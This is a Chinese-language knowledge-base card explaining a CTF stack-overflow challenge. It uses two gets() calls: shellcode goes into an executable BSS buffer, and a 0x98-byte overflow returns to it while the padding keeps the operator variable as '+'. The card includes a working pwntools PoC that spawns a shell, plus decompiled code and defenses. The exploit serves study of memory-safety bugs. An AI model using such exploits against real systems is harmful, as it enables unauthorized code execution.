---
id: binary-pwn-stack-two-gets-bss-shellcode-overflow-preserve-operator
title: 无 NX 无 PIE 的 gets 双入口题：welcome 的 gets 把 shellcode 写入 BSS，do_calc 第二处 gets 用 0x98 字节栈溢出返回 BSS 地址，填充串须保留运算符变量为 + 以免提前 exit
type: scenario
domain: binary
path: binary/pwn/stack
technique: two-gets-bss-shellcode-stack-overflow-preserve-operator
tags:
- pwn
- stack
- shellcode
- bss
- ret2shellcode
- no-nx
- no-pie
- gets
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1346
  verified_at: '2026-12-17T05:08:19+08:00'
  notes: 已对照原文全文与图片核对：checksec amd64-64-little/Partial RELRO/No canary/NX disabled/No PIE 0x400000/RWX、welcome gets(&name) 写 BSS、do_calc 局部变量 v1 [rbp-0x90]/nptr [rbp-0x50]/v5 [rbp-1]、0x98 覆盖返回地址、填充保留运算符 v5='+'、name_addr 0x601080 与原文 PoC 一致；未改卡片内容（仅确认无题目名）。未设 affected_versions；未执行 PoC。
url: /docs/binary/pwn/stack/binary-pwn-stack-two-gets-bss-shellcode-overflow-preserve-operator/
draft: false
kb_aliases:
- gets 写 BSS shellcode
- 两处 gets 组合写 shellcode 与溢出
- 无 NX 返回到 BSS shellcode
- 0x98 栈溢出返回 BSS
- 计算器题 ret2bss
- 溢出填充保留运算符
---

## 一句话结论

程序同时提供两处 `gets`：`welcome()` 里的 `gets(&name)` 把 shellcode 写进无 PIE 的 BSS 全局缓冲区，`do_calc()` 里的 `gets(&v1)` 从 rbp-0x90 的局部变量一路溢出 0x98 字节覆盖返回地址并写成 BSS 地址，函数返回即执行 shellcode。填充到返回地址的 0x98 字节会经过运算符变量 `v5`（rbp-1），因此填充字符必须保持为合法运算符（如 `+`），否则函数在返回前就走到 `exit(0)`。

## 原理

- **保护与两处输入点**：checksec 为 `amd64-64-little`、Partial RELRO、No canary、NX disabled、No PIE (0x400000)、Has RWX segments——没有 NX 且代码地址固定，优先考虑写 shellcode。
- **welcome 的 BSS 写入**：`welcome()` 执行 `gets(&name)`，`name` 是全局（.bss）缓冲区；No PIE 下其地址固定（本文为 0x601080），可写且所在段可执行，因此既能存放 shellcode 也能作为跳转目标。
- **do_calc 的栈溢出**：`do_calc()` 的局部变量布局为 `char v1 [rbp-0x90]`、`char nptr [rbp-0x50]`、`char v5 [rbp-1]`。`gets(&v1)` 向 rbp-0x90 读入任意长度，从 v1 到返回地址（rbp+8）的距离为 0x90 + 8 = 0x98 字节。
- **运算符变量是必经之地**：`v5`（rbp-1）位于 v1+0x8f，正好落在 0x98 字节的填充区内。`do_calc()` 先用 `getchar()` 把运算符读进 v5 并校验其属于 `{'+','-','*'}`，再 `gets(&nptr)`、`gets(&v1)` 读两个操作数；第二次 `gets` 之后代码仍要用 v5 分支（`v5 == 43` 打印和、`v5 == '-'` 打印差、否则 `puts("How did I get here?")` 后 `exit(0)`）。若溢出填充把 v5 改成别的字节，函数会在 `printf` 之和并返回之前退出。因此填充用 `'+'`（0x2b），v5 仍是合法运算符，流程走到 `printf("The sum is: ...")` 返回时由被覆盖的返回地址跳回 BSS。
- **返回 BSS**：第二次 `gets` 的内容末尾写 `p64(name_addr)`，`do_calc` 结束时的 `ret` 落到 name 缓冲区开头的 shellcode。第一个操作数 `gets(&nptr)` 同样可溢出（偏移不同），作者选的是 `gets(&v1)` 这条。

## 触发条件

- 二进制无 NX（或含 RWX 段）且无 PIE：BSS 全局缓冲区地址固定、可直接执行。
- 程序先用一次输入把数据读入可执行的全局缓冲区，另有至少一处 `gets` 类无长度限制的栈溢出。
- 溢出路径上存在被后续逻辑读取的局部变量（本例是运算符 v5），其值必须落在程序认可的合法集合内，否则流程会被提前截断。

## 利用步骤

1. checksec：确认 NX disabled、No PIE、RWX。
2. IDA 定位：`welcome()` 的 `gets(&name)`（name 在 BSS，记下地址）与 `do_calc()` 的 `gets(&v1)`（v1 在 rbp-0x90）。
3. 计算偏移：v1 到返回地址 0x98；确认 v5（rbp-1）在填充区内，填充字符取 `'+'`。
4. 交互顺序：先给 name 发 `asm(shellcraft.sh())`；运算符发 `'+'`；第一个操作数发任意数字（如 `123`）；第二个操作数发 `'+'*0x98 + p64(name_addr)`。
5. 程序打印完 sum 后 `do_calc` 返回，跳到 BSS 执行 shellcode。

## PoC

```python
from pwn import *

p = remote('HOST', 9000)
name_addr = 0x601080
p.sendlineafter('name?\n', asm(shellcraft.sh()))   # gets(&name) -> BSS shellcode
p.sendline('+')                                     # 合法运算符；后面填充也保持 '+'
p.sendline('123')                                   # 第一个操作数
p.sendline('+' * 0x98 + p64(name_addr))             # 0x98 覆盖到返回地址 -> BSS
p.interactive()
```

关键反编译片段：

```c
int welcome() {
  puts("What is your name?");
  gets(&name);                 // name 在 .bss，No PIE 地址固定
  return printf("Hello %s\n", &name);
}
int do_calc() {
  char v1;      // [rbp-0x90]
  char nptr;    // [rbp-0x50]
  char v5;      // [rbp-1]
  v5 = getchar();
  if (v5 != '*' && v5 != '+' && v5 != '-') exit(0);
  gets(&nptr);
  gets(&v1);                   // 溢出 0x98 到返回地址，v5 在填充区内
  ...
  if (v5 == 43) return printf("The sum is: %ld\n", v4 + v3);
  if (v5 != '*') { puts("How did I get here?"); exit(0); }
}
```

## 变体与关联

- 关联：[[binary-pwn-stack-ret2shellcode-mprotect-bss-rwx-page]]（同样是“name 在 BSS + 栈溢出返回到 name 的 shellcode”，但那条链依赖程序自己 `mprotect` 把 BSS 页变 RWX；本题是全局 NX disabled，无需 mprotect）、[[binary-pwn-stack-ret2shellcode-rwx-bss-strncpy-self-copy]]（用 strncpy 把栈上 shellcode 拷到 RWX BSS）、[[binary-pwn-stack-menu-magic-var-leak-ret2shellcode]]（无 NX 栈上直接执行 shellcode）。
- 变体：溢出区内若还有长度、开关、魔数等校验变量，填充字节必须取能通过校验的值；若被覆盖的变量还会参与后续计算（如 `atol`），可把对应位置拼成期望的值。
- 边界：shellcode 由 `gets` 读入，不能包含换行符 `0x0a`（`asm(shellcraft.sh())` 通常不含；必要时改用短 shellcode 或二次 read 写入）。

## 检测与防御

- 用 `fgets(buf, sizeof(buf), stdin)` / `read` 取代 `gets`；开启 NX、PIE、stack canary；不要把可写缓冲区放在可执行段。
- 审计时先用 checksec 看 NX/PIE；见到 `gets` + RWX/可执行 BSS + 固定地址，可直接按 ret2shellcode 验证。
